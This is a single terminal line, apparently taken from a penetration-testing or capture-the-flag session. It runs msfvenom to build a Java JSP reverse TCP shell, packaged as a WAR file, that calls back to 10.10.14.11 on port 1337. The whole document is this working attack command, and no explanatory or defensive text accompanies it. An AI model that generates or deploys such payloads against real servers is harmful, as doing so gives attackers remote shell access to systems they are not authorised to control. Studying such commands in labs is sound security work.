
└─$ msfvenom -p java/jsp_shell_reverse_tcp LHOST=10.10.14.11 LPORT=1337 -f war > shell.war 
